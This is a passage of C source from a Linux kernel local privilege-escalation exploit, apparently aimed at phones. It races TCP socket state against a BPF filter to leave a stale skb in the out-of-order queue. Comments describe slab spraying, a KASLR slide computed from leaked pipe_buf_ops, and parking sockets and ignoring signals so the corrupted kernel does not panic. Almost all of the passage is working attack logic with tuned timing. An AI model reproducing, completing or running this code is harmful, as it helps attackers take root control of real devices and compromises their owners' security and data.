		lane->early_v = sent;
	else
		lane->late_v = sent;
	if (sent != (ssize_t)OOO_LEN)
		return;
	lane->v_send_ns = monotonic_ns();
	lane->v_done = true;
	lane->l_before_v = lane->l_done;
	lane->peer_inflight_at_v =
		atomic_load_explicit(&lane->old->done,
				     memory_order_acquire) == 0;
	lane->peer_inflight_sampled = true;
}

static int distinct_lane_connect_until(int fd,
				       const struct sockaddr *address,
				       socklen_t address_length,
				       uint64_t deadline_ns)
{
	unsigned int fast_attempts = 0;

	for (;;) {
		int result = connect(fd, address, address_length);

		if (result == 0 || (result < 0 && errno == EISCONN))
			return 0;
		if (result < 0 && errno != EINPROGRESS && errno != EALREADY &&
		    errno != EINTR)
			return errno;
		if (interrupted != 0 || monotonic_ns() >= deadline_ns)
			return ETIMEDOUT;
		if (fast_attempts >= DISTINCT_FAST_CONNECTS)
			break;
		fast_attempts++;
		cpu_relax_local();
	}

	for (;;) {
		struct pollfd descriptor = { .fd = fd, .events = POLLOUT };
		uint64_t now = monotonic_ns();
		uint64_t remaining_ns;
		int timeout_ms;
		int result;
		int socket_error = 0;
		socklen_t error_length = sizeof(socket_error);

		if (interrupted != 0 || now >= deadline_ns)
			return ETIMEDOUT;
		remaining_ns = deadline_ns - now;
		timeout_ms = (int)((remaining_ns + UINT64_C(999999)) /
				   UINT64_C(1000000));
		if (timeout_ms < 1)
			timeout_ms = 1;
		result = poll(&descriptor, 1, timeout_ms);
		if (result < 0) {
			if (errno == EINTR)
				continue;
			return errno;
		}
		if (result == 0)
			return ETIMEDOUT;
		if (getsockopt(fd, SOL_SOCKET, SO_ERROR, &socket_error,
			       &error_length) != 0)
			return errno;
		return socket_error;
	}
}

static void *distinct_dual_thread(void *opaque)
{
	struct distinct_dual_lane *lane = opaque;
	unsigned char lost[LOST_LEN];
	unsigned char victim_data[OOO_LEN];
	int result;
	int saved;

	(void)pthread_setname_np(pthread_self(),
				lane->sender ? "distinct-q" : "distinct-v");
	lane->final_error = pin_current_thread(lane->cpu);
	if (lane->final_error != 0)
		goto out;
	if (lane->sender && distinct_dual_prefill_hook)
		distinct_dual_prefill_hook(lane->cpu);
	memset(lost, 'L', sizeof(lost));
	memset(victim_data, 'V', sizeof(victim_data));
	atomic_store_explicit(&lane->ready, 1, memory_order_release);
	{
		int probe_err = distinct_qslot_timed_probe(lane);

		if (probe_err != 0) {
			lane->final_error = probe_err;
			goto out;
		}
	}
	while (atomic_load_explicit(&lane->go, memory_order_acquire) == 0) {
		if (atomic_load_explicit(&lane->cancel,
					 memory_order_acquire) != 0 || stopping()) {
			lane->final_error = ECANCELED;
			goto out;
		}
		(void)distinct_futex_wait(&lane->go, 0);
	}
	if (atomic_load_explicit(&lane->cancel, memory_order_acquire) != 0) {
		lane->final_error = ECANCELED;
		goto out;
	}
	if (lane->sender && distinct_dual_qslot_release_hook) {
		uint64_t expire = __atomic_load_n(
			&lane->old->storm_expire_ns, __ATOMIC_ACQUIRE);
		uint64_t sb_attempt = __atomic_load_n(
			&g_storm_attempt_send_before_ns, __ATOMIC_ACQUIRE);
		uint64_t send_before = sb_attempt != 0 ?
			sb_attempt : g_storm_send_before_ns;
		int release_error;

		if (expire != 0)
			__atomic_store_n(&g_qslot_target_ns,
					 expire > send_before ?
					 expire - send_before : 0,
					 __ATOMIC_RELEASE);
		release_error = distinct_dual_qslot_release_hook();
		if (release_error != 0) {
			lane->final_error = release_error;
			goto out;
		}
	}
	while (!stopping() && monotonic_ns() < lane->start_ns)
		cpu_relax_local();
	lane->connect_start_ns = monotonic_ns();
	result = connect(lane->fd,
			 (const struct sockaddr *)&lane->destination,
			 sizeof(lane->destination));
	saved = result == 0 ? 0 : errno;
	lane->connect_return_ns = monotonic_ns();
	lane->first_connect_errno = saved;
	if (result != 0 && saved != EINPROGRESS && saved != EALREADY &&
	    saved != EINTR && saved != EISCONN) {
		lane->final_error = saved;
		goto out;
	}
	if (lane->sender) {
		lane->early_l = send(lane->fd, lost, sizeof(lost),
				     MSG_DONTWAIT | MSG_NOSIGNAL);
		lane->l_done = lane->early_l == (ssize_t)sizeof(lost);
		distinct_sample_v(lane,
			send(lane->fd, victim_data, sizeof(victim_data),
			     MSG_DONTWAIT | MSG_NOSIGNAL), true);
	}
	lane->final_error = distinct_lane_connect_until(
		lane->fd, (const struct sockaddr *)&lane->destination,
		sizeof(lane->destination), lane->deadline_ns);
	if (lane->final_error != 0)
		goto out;
	lane->connected_ns = monotonic_ns();
	if (lane->sender && !lane->l_done) {
		lane->late_l = send(lane->fd, lost, sizeof(lost),
				    MSG_DONTWAIT | MSG_NOSIGNAL);
		lane->l_done = lane->late_l == (ssize_t)sizeof(lost);
	}
	if (lane->sender && lane->l_done && !lane->v_done)
		distinct_sample_v(lane,
			send(lane->fd, victim_data, sizeof(victim_data),
			     MSG_DONTWAIT | MSG_NOSIGNAL), false);
	if (lane->sender && (!lane->l_done || !lane->v_done))
		lane->final_error = errno != 0 ? errno : EIO;

out:
	atomic_store_explicit(&lane->ready, 1, memory_order_release);
	atomic_store_explicit(&lane->done, 1, memory_order_release);
	return NULL;
}

static void *distinct_q_listener_thread(void *opaque)
{
	struct distinct_dual_lane *lane = opaque;
	unsigned char lost[LOST_LEN];
	unsigned char victim_data[OOO_LEN];
	int accepted = -1;
	int saved = 0;

	(void)pthread_setname_np(pthread_self(), "distinct-qlist");
	lane->final_error = pin_current_thread(lane->cpu);
	if (lane->final_error != 0)
		goto out;
	if (distinct_dual_prefill_hook)
		distinct_dual_prefill_hook(lane->cpu);
	memset(lost, 'L', sizeof(lost));
	memset(victim_data, 'V', sizeof(victim_data));
	atomic_store_explicit(&lane->ready, 1, memory_order_release);
	while (atomic_load_explicit(&lane->go, memory_order_acquire) == 0) {
		if (atomic_load_explicit(&lane->cancel,
					 memory_order_acquire) != 0 ||
		    stopping()) {
			lane->final_error = ECANCELED;
			goto out;
		}
		(void)distinct_futex_wait(&lane->go, 0);
	}
	if (atomic_load_explicit(&lane->cancel, memory_order_acquire) != 0) {
		lane->final_error = ECANCELED;
		goto out;
	}
	lane->connect_start_ns = monotonic_ns();
	for (;;) {
		accepted = accept(lane->fd, NULL, NULL);
		if (accepted >= 0)
			break;
		saved = errno;
		if (saved != EAGAIN && saved != EWOULDBLOCK && saved != EINTR) {
			lane->final_error = saved;
			goto out;
		}
		if (stopping() ||
		    atomic_load_explicit(&lane->cancel, memory_order_acquire) != 0) {
			lane->final_error = ECANCELED;
			goto out;
		}
		if (monotonic_ns() >= lane->deadline_ns) {
			lane->final_error = ETIMEDOUT;
			goto out;
		}
		{
			struct pollfd pfd = { .fd = lane->fd, .events = POLLIN };
			int pr = poll(&pfd, 1, 1);
			if (pr < 0 && errno != EINTR) {
				lane->final_error = errno;
				goto out;
			}
		}
	}
	lane->connect_return_ns = monotonic_ns();
	lane->connected_ns = lane->connect_return_ns;
	lane->accepted_fd = accepted;
	{
		int one = 1;
		(void)setsockopt(accepted, IPPROTO_TCP, TCP_NODELAY, &one,
				 sizeof(one));
	}
	lane->early_l = send(accepted, lost, sizeof(lost),
			     MSG_DONTWAIT | MSG_NOSIGNAL);
	lane->l_done = lane->early_l == (ssize_t)sizeof(lost);
	distinct_sample_v(lane,
		send(accepted, victim_data, sizeof(victim_data),
		     MSG_DONTWAIT | MSG_NOSIGNAL), true);
	if (!lane->l_done || !lane->v_done)
		lane->final_error = errno != 0 ? errno : EIO;
out:
	atomic_store_explicit(&lane->ready, 1, memory_order_release);
	atomic_store_explicit(&lane->done, 1, memory_order_release);
	return NULL;
}

static bool race_log_verbose(void)
{
	static int cached = -1;

	if (cached < 0) {
		const char *e = getenv("UAR_RACE_VERBOSE");

		cached = (e != NULL && e[0] != '\0' && atoi(e) != 0) ? 1 : 0;
	}
	return cached != 0;
}

#define RACE_VERBOSE_LOG(...) \
	do { \
		if (race_log_verbose()) \
			fprintf(stderr, __VA_ARGS__); \
	} while (0)

static bool distinct_wait_lanes(struct distinct_dual_lane *v_lane,
				struct distinct_dual_lane *q_lane,
				atomic_int *field_v, atomic_int *field_q,
				uint64_t deadline_ns)
{
	while (atomic_load_explicit(field_v, memory_order_acquire) == 0 ||
	       atomic_load_explicit(field_q, memory_order_acquire) == 0) {
		(void)v_lane;
		(void)q_lane;
		if (interrupted != 0 || monotonic_ns() >= deadline_ns)
			return false;
		cpu_relax_local();
	}
	return true;
}

static int distinct_run_dual_race(const struct distinct_config *config,
				  const struct sock_filter *filter,
				  int old_cpu, int morph_cpu, int v_cpu,
				  int q_cpu,
				  struct distinct_race_result *result)
{
	unsigned int attempt;
	unsigned int attempts_done = 0;
	unsigned int pi_miss = 0;
	unsigned int ooo_miss = 0;
	unsigned int gate_miss = 0;
	unsigned int usable_root_ooo0 = 0;
	unsigned int usable_root_rmem = 0;
	unsigned int usable_root_info = 0;
	unsigned int max_morph_fails = 8U;

	{
		const char *mfe = getenv("MORPH_FAIL_BUDGET");
		if (mfe != NULL && mfe[0] != '\0') {
			unsigned long v = strtoul(mfe, NULL, 0);
			if (v >= 1UL && v <= 32UL)
				max_morph_fails = (unsigned int)v;
		}
	}

	memset(result, 0, sizeof(*result));
	result->victim_fd = -1;
	result->q_fd = -1;
	result->old_fd = -1;
	for (attempt = 1; attempt <= config->attempts && !stopping(); attempt++) {
		/* Each morphed-but-unusable attempt retains victim/q/old sockets in
		 * result->held[] and keepers, pinning fclone objects across partial
		 * slabs on q_cpu.  Past a small budget those slabs cannot be freed as
		 * empty order-2 pages at reclaim time, so both the kmalloc-512 txopt
		 * spray and decoy B can miss the stale skb2 slot (leaving SLUB's
		 * freepointer at +0xf8).  Fail closed early instead of racing into
		 * a high-fragmentation purge. */
		if (result->held_count >= max_morph_fails) {
			fprintf(stderr,
				"MORPH_FAIL_BUDGET held=%u max=%u; stopping race before slab fragmentation\n",
				result->held_count, max_morph_fails);
			break;
		}
		struct sockaddr_in6 victim_address;
		struct sockaddr_in6 q_address;
		struct sockaddr unspecified = { .sa_family = AF_UNSPEC };
#ifdef PHONE_CHILD_OLD
		struct distinct_old_arg *old_shared = NULL;
#define old (*old_shared)
#else
		struct distinct_old_arg old;
#endif
		struct distinct_dual_lane v_lane;
		struct distinct_dual_lane q_lane;
#ifdef PHONE_CHILD_OLD
		pid_t old_pid = -1;
#else
		pthread_t old_thread_id;
#endif
		pthread_t v_thread_id;
		pthread_t q_thread_id;
		uint64_t start_ns;
#ifdef PHONE_WARM
		(void)pin_current_thread(v_cpu);
		busy_wait_us(50000);
		(void)pin_current_thread(q_cpu);
		busy_wait_us(50000);
#endif
		uint64_t deadline_ns;
		uint64_t morph_ns = 0;
		unsigned int victim_ooo = 0;
		unsigned int victim_ooo_after = 0;
		unsigned int victim_rmem = UINT_MAX;
		unsigned int victim_backlog = UINT_MAX;
		int victim_fd = -1;
		int q_fd = -1;
		int info_error = 0;
		int post_info_error = 0;
		int rmem_error = 0;
		int thread_error;
		bool old_started = false;
		bool v_started = false;
		bool q_started = false;
		bool old_joined = false;
		bool v_joined = false;
		bool q_joined = false;
		bool lanes_ready = false;
		bool lanes_done = false;
		bool morphed = false;
		bool candidate_gate;
		bool root_gate;
		bool usable_gate;
		bool connected;
		uint16_t victim_port = (uint16_t)(DISTINCT_BASE_PORT + lab_port_shift +
						   config->port_offset + attempt - 1U);
		uint16_t q_port = (uint16_t)(DISTINCT_BASE_PORT + lab_port_shift +
						DISTINCT_PORT_GAP + config->port_offset +
						attempt - 1U);

		if (pin_current_thread(morph_cpu) != 0)
			return EINVAL;
#ifdef PHONE_CHILD_OLD
		old_shared = mmap_compat(sizeof(*old_shared),
				  PROT_READ | PROT_WRITE,
				  MAP_SHARED | MAP_ANONYMOUS);
		if (old_shared == MAP_FAILED) {
			old_shared = NULL;
			info_error = ENOMEM;
			goto safe_round_done;
		}
		memset(old_shared, 0, sizeof(*old_shared));
		old_shared->fd = -1;
#endif
		victim_fd = distinct_make_victim(filter, victim_port,
						 &victim_address);
		if (victim_fd < 0) {
			info_error = -victim_fd;
			victim_fd = -1;
			goto safe_round_done;
		}
		q_fd = distinct_make_q(q_port, &q_address);
		if (q_fd < 0) {
			info_error = -q_fd;
			q_fd = -1;
			goto safe_round_done;
		}
		distinct_old_init(&old, ntohs(victim_address.sin6_port), old_cpu);
		distinct_lane_init(&v_lane, victim_fd, v_cpu, false, &q_address,
				   &old);
		distinct_lane_init(&q_lane, q_fd, q_cpu, true, &victim_address,
				   &old);
		{
			const char *qse = getenv("Q_LISTEN");
			q_lane.listener_mode = (qse && atoi(qse) != 0);
		}
		if (q_lane.listener_mode && listen(q_fd, 16) != 0) {
			info_error = errno;
			goto safe_round_done;
		}
#ifdef PHONE_CHILD_OLD
		old_pid = distinct_spawn_old_process(old_shared);
		if (old_pid < 0) {
			info_error = errno;
			goto safe_round_done;
		}
		old_started = true;
#endif
		thread_error = pthread_create(&v_thread_id, NULL,
					      distinct_dual_thread, &v_lane);
		if (thread_error != 0) {
			info_error = thread_error;
			goto safe_round_done;
		}
		v_started = true;
		thread_error = pthread_create(&q_thread_id, NULL,
					      q_lane.listener_mode ?
					      distinct_q_listener_thread :
					      distinct_dual_thread, &q_lane);
		if (thread_error != 0) {
			info_error = thread_error;
			goto safe_round_done;
		}
		q_started = true;
		lanes_ready = distinct_wait_lanes(
			&v_lane, &q_lane, &v_lane.ready, &q_lane.ready,
			deadline_after_ms(BARRIER_TIMEOUT_MS));
		if (!lanes_ready) {
			info_error = ETIMEDOUT;
			goto safe_round_done;
		}
#ifndef PHONE_CHILD_OLD
		thread_error = pthread_create(&old_thread_id, NULL,
					      distinct_old_thread, &old);
		if (thread_error != 0) {
			info_error = thread_error;
			goto safe_round_done;
		}
		old_started = true;
#endif
		if (!distinct_wait_nonzero(&old.ready,
					   deadline_after_ms(BARRIER_TIMEOUT_MS)) ||
		    atomic_load_explicit(&old.error, memory_order_acquire) != 0) {
			info_error = atomic_load_explicit(&old.error,
						  memory_order_acquire);
			if (info_error == 0)
				info_error = ETIMEDOUT;
			goto safe_round_done;
		}
		{
			const char *ce = getenv("COOL_MS");
			unsigned long cool_ms = ce ? strtoul(ce, NULL, 0) : 100UL;
			if (cool_ms > 0) {
				struct timespec cts;
				cts.tv_sec = (time_t)(cool_ms / 1000UL);
				cts.tv_nsec = (long)((cool_ms % 1000UL) * 1000000UL);
				(void)nanosleep(&cts, NULL);
			}
		}
		if (distinct_dual_flush_hook)
			distinct_dual_flush_hook();
		{
			/* Cover the send path up to the victim's BPF hot path
			 * under both fast and loaded CPU states.  Attempt 1
			 * uses exactly the configured base (the 2.1.26 lesson:
			 * too-small send_before fires the storm before the
			 * filter), then alternate both sides so a default
			 * 4-attempt slot still tries 80/90/70/100 us for the
			 * default 80 us base instead of only the early tail. */
			static const int sweep_us[16] = {
				0, 10, -10, 20, -20, 30, -30, 45,
				-45, 60, -60, 70, -70, 80, 100, 120
			};
			int64_t sb = (int64_t)g_storm_send_before_ns +
				(int64_t)sweep_us[(attempt - 1U) % 16U] *
				INT64_C(1000);

			if (sb < INT64_C(10000))
				sb = INT64_C(10000);
			__atomic_store_n(&g_storm_attempt_send_before_ns,
					 (uint64_t)sb, __ATOMIC_RELEASE);
		}
		atomic_store_explicit(&old.go, 1, memory_order_release);
		distinct_futex_wake(&old.go);
		if (g_storm_enabled &&
		    !distinct_wait_nonzero(&old.storm_armed,
					   deadline_after_ms(BARRIER_TIMEOUT_MS))) {
			info_error = ETIMEDOUT;
			goto safe_round_done;
		}
		if (!distinct_wait_nonzero(&old.armed,
					   deadline_after_ms(BARRIER_TIMEOUT_MS))) {
			info_error = ETIMEDOUT;
			goto safe_round_done;
		}
		{
			/* Morph only after the hrtimer storm has actually
			 * expired on old_cpu.  When the storm fires inside
			 * the victim BPF hot path, old_cpu is paused in that
			 * filter at +send_before; delaying the morph until a
			 * little after that point guarantees connect(AF_UNSPEC)
			 * runs while the filter is in flight even when the
			 * pre-filter syscall path is longer on a loaded CPU.
			 * A fixed 50 us delay used to race ahead of the
			 * filter start and made almost every candidate attempt
			 * fail root_rmem. */
			unsigned int morph_delay_us = config->delay_us;

			if (g_storm_enabled) {
				uint64_t sb_attempt = __atomic_load_n(
					&g_storm_attempt_send_before_ns,
					__ATOMIC_ACQUIRE);
				uint64_t sb = sb_attempt != 0 ?
					sb_attempt : g_storm_send_before_ns;
				uint64_t after_us = (sb + UINT64_C(999)) /
					UINT64_C(1000) + 50U;

				if (after_us > morph_delay_us &&
				    after_us <= UINT64_C(10000))
					morph_delay_us = (unsigned int)after_us;
			}
			busy_wait_us(morph_delay_us);
		}
		if (connect(victim_fd, &unspecified, sizeof(unspecified)) != 0) {
			info_error = errno;
			goto safe_round_done;
		}
		morph_ns = monotonic_ns();
		morphed = true;
		result->quarantine_required = true;
		{
			int defer_zero = 0;
			(void)setsockopt(victim_fd, IPPROTO_TCP, TCP_DEFER_ACCEPT,
					 &defer_zero, sizeof(defer_zero));
		}
#if defined(PHONE_MEMBARRIER) || defined(PHONE_MPROTECT)
		atomic_store_explicit(&old.mb_start, 1,
				      memory_order_release);
#endif
		start_ns = monotonic_ns() + config->lead_ns;
		deadline_ns = deadline_after_ms(CONNECT_TIMEOUT_MS);
		v_lane.start_ns = start_ns + config->v_lag_ns;
		q_lane.start_ns = start_ns + config->q_lag_ns;
		v_lane.deadline_ns = deadline_ns;
		q_lane.deadline_ns = deadline_ns;
		atomic_store_explicit(&v_lane.go, 1, memory_order_release);
		distinct_futex_wake(&v_lane.go);
		atomic_store_explicit(&q_lane.go, 1, memory_order_release);
		distinct_futex_wake(&q_lane.go);
		lanes_done = distinct_wait_lanes(
			&v_lane, &q_lane, &v_lane.done, &q_lane.done,
			deadline_ns);
		if (!lanes_done) {
			atomic_store_explicit(&v_lane.cancel, 1,
					      memory_order_release);
			atomic_store_explicit(&q_lane.cancel, 1,
					      memory_order_release);
		}
		(void)pthread_join(v_thread_id, NULL);
		v_joined = true;
		(void)pthread_join(q_thread_id, NULL);
		q_joined = true;
		if (q_lane.listener_mode && q_lane.accepted_fd >= 0) {
			if (q_fd >= 0)
				close(q_fd);
			q_fd = q_lane.accepted_fd;
			q_lane.accepted_fd = -1;
		}
		info_error = read_ooo_packets(victim_fd, &victim_ooo);
		candidate_gate = q_lane.v_done &&
			q_lane.peer_inflight_sampled &&
			q_lane.peer_inflight_at_v && victim_ooo != 0U;
		connected = v_lane.final_error == 0 && q_lane.final_error == 0;
		usable_gate = candidate_gate && connected && q_lane.l_before_v;
		attempts_done++;
		if (!usable_gate) {
			if (!q_lane.peer_inflight_sampled ||
			    !q_lane.peer_inflight_at_v)
				pi_miss++;
			else if (!q_lane.v_done || victim_ooo == 0U)
				ooo_miss++;
			else
				gate_miss++;
		}
		RACE_VERBOSE_LOG(
			"RACEGATE a=%u ooo=%u vd=%d ps=%d pi=%d conn=%d lbv=%d qe=%d ve=%d\n",
			attempt, victim_ooo, q_lane.v_done ? 1 : 0,
			q_lane.peer_inflight_sampled ? 1 : 0,
			q_lane.peer_inflight_at_v ? 1 : 0,
			connected ? 1 : 0, q_lane.l_before_v ? 1 : 0,
			q_lane.final_error, v_lane.final_error);
		RACE_VERBOSE_LOG(
			"RACETIME a=%u old_start=%llu old_end=%llu old_ns=%llu morph=%llu v_send=%llu v_from_start=%llu\n",
			attempt,
			(unsigned long long)old.send_start_ns,
			(unsigned long long)old.send_end_ns,
			(unsigned long long)(old.send_end_ns >=
				old.send_start_ns ?
				old.send_end_ns - old.send_start_ns : 0),
			(unsigned long long)morph_ns,
			(unsigned long long)q_lane.v_send_ns,
			(unsigned long long)(q_lane.v_send_ns >=
				q_lane.start_ns ?
				q_lane.v_send_ns - q_lane.start_ns : 0));
		RACE_VERBOSE_LOG(
			"RACELANE a=%u q_start=%llu q_conn_start=%llu q_conn_ret=%llu q_connected=%llu q_early_l=%zd q_early_v=%zd q_late_l=%zd q_late_v=%zd v_start=%llu v_conn_start=%llu v_conn_ret=%llu v_connected=%llu\n",
			attempt,
			(unsigned long long)q_lane.start_ns,
			(unsigned long long)q_lane.connect_start_ns,
			(unsigned long long)q_lane.connect_return_ns,
			(unsigned long long)q_lane.connected_ns,
			q_lane.early_l, q_lane.early_v,
			q_lane.late_l, q_lane.late_v,
			(unsigned long long)v_lane.start_ns,
			(unsigned long long)v_lane.connect_start_ns,
			(unsigned long long)v_lane.connect_return_ns,
			(unsigned long long)v_lane.connected_ns);
		if (usable_gate) {
			int shield_error = set_integer_option(
				victim_fd, IPPROTO_IPV6, IPV6_MINHOPCOUNT, 200);

			if (shield_error != 0) {
				keeper_hold_fd(victim_fd);
				keeper_hold_fd(q_fd);
#ifndef PHONE_CHILD_OLD
				keeper_hold_fd(old.fd);
#endif
				distinct_quarantine(
					"IPv6 reset shield failed after candidate gate",
					false);
			}
			if (!distinct_wait_nonzero(
					&old.done,
					deadline_after_ms(BARRIER_TIMEOUT_MS)) ||
			    atomic_load_explicit(&old.error,
						 memory_order_acquire) != 0) {
				keeper_hold_fd(victim_fd);
				keeper_hold_fd(q_fd);
#ifndef PHONE_CHILD_OLD
				keeper_hold_fd(old.fd);
#endif
				distinct_quarantine(
					"old child-purge completion failed", false);
			}
#ifdef PHONE_CHILD_OLD
#ifndef PHONE_OLD_HOLD
			if (old_pid > 0) {
				(void)waitpid(old_pid, NULL, 0);
				old_pid = -1;
			}
#endif
#else
			(void)pthread_join(old_thread_id, NULL);
#endif
			old_joined = true;
			RACE_VERBOSE_LOG(
				"RACEDONE a=%u old_ns=%llu old_end=%llu v_send=%llu q_connected=%llu v_connected=%llu\n",
				attempt,
				(unsigned long long)(old.send_end_ns >= old.send_start_ns ?
					old.send_end_ns - old.send_start_ns : 0),
				(unsigned long long)old.send_end_ns,
				(unsigned long long)q_lane.v_send_ns,
				(unsigned long long)q_lane.connected_ns,
				(unsigned long long)v_lane.connected_ns);
			post_info_error = read_ooo_packets(victim_fd,
							   &victim_ooo_after);
			rmem_error = read_socket_meminfo(victim_fd, &victim_rmem,
							 &victim_backlog);
		}
		if (usable_gate && post_info_error == 0 && rmem_error == 0 &&
		    (victim_rmem != 0U || victim_backlog != 0U)) {
			const char *rpe = getenv("ROOT_POLL_MS");
			unsigned long poll_ms = rpe != NULL && rpe[0] != '\0' ?
				strtoul(rpe, NULL, 0) : 50UL;
			uint64_t poll_end;
			uint64_t poll_start;

			if (poll_ms == 0UL)
				poll_ms = 1UL;
			if (poll_ms > 500UL)
				poll_ms = 500UL;
			poll_end = monotonic_ns() +
				(uint64_t)poll_ms * UINT64_C(1000000);
			poll_start = monotonic_ns();
			while (monotonic_ns() < poll_end && interrupted == 0) {
				unsigned int pr = 0, pb = 0;
				cpu_relax_local();
				if (read_socket_meminfo(victim_fd, &pr, &pb) != 0)
					break;
				if (pr == 0U && pb == 0U) {
					victim_rmem = pr;
					victim_backlog = pb;
					break;
				}
			}
			RACE_VERBOSE_LOG("RACEPOLL a=%u waited_us=%llu rmem=%u bl=%u\n",
				attempt,
				(unsigned long long)((monotonic_ns() - poll_start) / 1000U),
				victim_rmem, victim_backlog);
		}
		{
			int oerr = -1; socklen_t olen = sizeof(oerr);
			struct tcp_info oi; socklen_t oisz = sizeof(oi);
			unsigned int ost = 999;
#ifdef PHONE_CHILD_OLD
			int ofd = -1;
#else
			int ofd = old.fd;
#endif
			if (ofd >= 0) {
				memset(&oi, 0, sizeof(oi));
				(void)getsockopt(ofd, SOL_SOCKET, SO_ERROR, &oerr, &olen);
				(void)getsockopt(ofd, IPPROTO_TCP, TCP_INFO, &oi, &oisz);
				ost = oi.tcpi_state;
			}
			RACE_VERBOSE_LOG("RACEOLD a=%u state=%u err=%d old_err=%d ooo_after=%u\n",
				attempt, ost, oerr,
				atomic_load_explicit(&old.error, memory_order_acquire),
				victim_ooo_after);
		}
		root_gate = usable_gate && post_info_error == 0 &&
			victim_ooo_after != 0U && rmem_error == 0 &&
			victim_rmem == 0U && victim_backlog == 0U;
		if (usable_gate && !root_gate) {
			if (post_info_error != 0 || rmem_error != 0)
				usable_root_info++;
			else if (victim_ooo_after == 0U)
				usable_root_ooo0++;
			else
				usable_root_rmem++;
		}
		RACE_VERBOSE_LOG(
			"RACEPOST a=%u pooo=%u rmem=%u bl=%u pie=%d rme=%d root=%d mb=%lu mp=%lu mbr=%d mbe=%d\n",
			attempt, victim_ooo_after, victim_rmem,
			victim_backlog, post_info_error, rmem_error,
			root_gate ? 1 : 0,
			(unsigned long)atomic_load_explicit(&old.mb_count,
							    memory_order_relaxed),
			(unsigned long)atomic_load_explicit(&old.mp_count,
							    memory_order_relaxed),
			atomic_load_explicit(&old.mb_helper_ready,
					     memory_order_relaxed),
			atomic_load_explicit(&old.mb_helper_error,
					     memory_order_relaxed));
		usable_gate = root_gate;
		if (!usable_gate) {
			goto safe_round_done;
		}

		fprintf(stderr,
			"RACE_WIN a=%u ooo=%u old_ns=%llu morph_to_v_us=%llu q_conn_us=%llu\n",
			attempt, victim_ooo_after,
			(unsigned long long)(old.send_end_ns >=
				old.send_start_ns ?
				old.send_end_ns - old.send_start_ns : 0),
			(unsigned long long)(q_lane.v_send_ns >= morph_ns ?
				(q_lane.v_send_ns - morph_ns) / 1000U : 0),
			(unsigned long long)(q_lane.connect_return_ns >=
				q_lane.connect_start_ns ?
				(q_lane.connect_return_ns -
				 q_lane.connect_start_ns) / 1000U : 0));
		result->hazardous = true;
		result->victim_fd = victim_fd;
		result->q_fd = q_fd;
		/* Park a duplicate of the hazardous victim socket in the
		 * keeper process.  If the exploit is later SIGKILLed, its
		 * fd-table teardown then only drops the parent's reference
		 * and never runs __tcp_close() on a socket whose OOO tree
		 * (or receive queue) still points at a stale skb. */
		keeper_hold_fd(victim_fd);
#ifdef PHONE_CHILD_OLD
		result->old_fd = -1;
#else
		result->old_fd = old.fd;
#endif
		result->attempt = attempt;
		result->victim_ooo = victim_ooo;
		return 0;

safe_round_done:
		if (v_started && !v_joined) {
			atomic_store_explicit(&v_lane.cancel, 1,
					      memory_order_release);
			atomic_store_explicit(&v_lane.go, 1, memory_order_release);
			(void)pthread_join(v_thread_id, NULL);
		}
		if (q_started && !q_joined) {
			atomic_store_explicit(&q_lane.cancel, 1,
					      memory_order_release);
			atomic_store_explicit(&q_lane.go, 1, memory_order_release);
			(void)pthread_join(q_thread_id, NULL);
		}
		if (old_started && !old_joined) {
			atomic_store_explicit(&old.cancel, 1,
					      memory_order_release);
			atomic_store_explicit(&old.go, 1, memory_order_release);
#ifdef PHONE_CHILD_OLD
#ifdef PHONE_OLD_HOLD
			atomic_store_explicit(&old.mb_stop, 1,
					      memory_order_release);
#else
			if (old_pid > 0) {
				(void)kill(old_pid, SIGKILL);
				(void)waitpid(old_pid, NULL, 0);
				old_pid = -1;
			}
#endif
#else
			(void)pthread_join(old_thread_id, NULL);
#endif
			old_joined = true;
		}
		if (morphed) {
			unsigned int held = result->held_count;

			if (held >= DISTINCT_MAX_ATTEMPTS) {
				keeper_hold_fd(victim_fd);
				keeper_hold_fd(q_fd);
#ifndef PHONE_CHILD_OLD
				keeper_hold_fd(old.fd);
#endif
				distinct_quarantine("retained-round array exhausted",
						    false);
			}
			result->held[held].victim_fd = victim_fd;
			result->held[held].q_fd = q_fd;
#ifdef PHONE_CHILD_OLD
			result->held[held].old_fd = -1;
#else
			result->held[held].old_fd = old.fd;
#endif
			/* These morphed sockets are abandoned on purpose:
			 * closing one with a dangling race tree would purge it
			 * and panic.  Hand duplicates to the keeper so process
			 * exit/kill cannot drop the last reference. */
			keeper_hold_fd(victim_fd);
			keeper_hold_fd(q_fd);
#ifndef PHONE_CHILD_OLD
			keeper_hold_fd(old.fd);
#endif
			result->held_count = held + 1U;
			result->quarantine_required = true;
			victim_fd = -1;
			q_fd = -1;
			old.fd = -1;
			continue;
		}
		if (q_fd >= 0)
			close(q_fd);
		if (victim_fd >= 0)
			close(victim_fd);
#ifndef PHONE_CHILD_OLD
		if (old_started && old.fd >= 0)
			close(old.fd);
#endif
	}
	fprintf(stderr,
		"RACE_SUMMARY attempts=%u root=0 pi_miss=%u ooo_miss=%u gate_miss=%u root_ooo0=%u root_rmem=%u root_info=%u morph_held=%u\n",
		attempts_done, pi_miss, ooo_miss, gate_miss,
		usable_root_ooo0, usable_root_rmem, usable_root_info,
		result->held_count);
	return stopping() ? ETIMEDOUT : EAGAIN;
}

#undef old

static bool distinct_validate_slide(uint64_t leaked_ops, uint64_t *slide)
{
	uint64_t ops_base = g_prof.leak_use_vmsplice ?
		g_prof.sym_user_page_pipe_buf_ops :
		g_prof.sym_anon_pipe_buf_ops;
	uint64_t displacement;

	if (ops_base == 0 || leaked_ops < ops_base)
		return false;
	displacement = leaked_ops - ops_base;
	if (displacement < g_prof.slide_min ||
	    displacement >= g_prof.slide_max ||
	    (displacement & (g_prof.slide_align - 1U)) != 0)
		return false;
	*slide = displacement;
	return true;
}

/* Once hazardous descriptors are parked there is no safe exit path: an
 * uncaught termination signal drops our references (and, if the whole app
 * cgroup is killed, the keepers' references too), letting __tcp_close()
 * walk dangling OOO/receive-queue state.  Ignore every catchable signal
 * before parking; only SIGKILL/reboot can end the process. */
static void park_ignore_catchable_signals(void)
{
	(void)signal(SIGHUP, SIG_IGN);
	(void)signal(SIGINT, SIG_IGN);
	(void)signal(SIGQUIT, SIG_IGN);
	(void)signal(SIGTERM, SIG_IGN);
	(void)signal(SIGALRM, SIG_IGN);
	(void)signal(SIGUSR1, SIG_IGN);
	(void)signal(SIGUSR2, SIG_IGN);
	(void)signal(SIGPIPE, SIG_IGN);
	(void)signal(SIGXCPU, SIG_IGN);
	(void)signal(SIGXFSZ, SIG_IGN);
}

static _Noreturn void distinct_quarantine(const char *reason, bool success)
{
	alarm(0);
	park_ignore_catchable_signals();
	fprintf(success ? stdout : stderr,
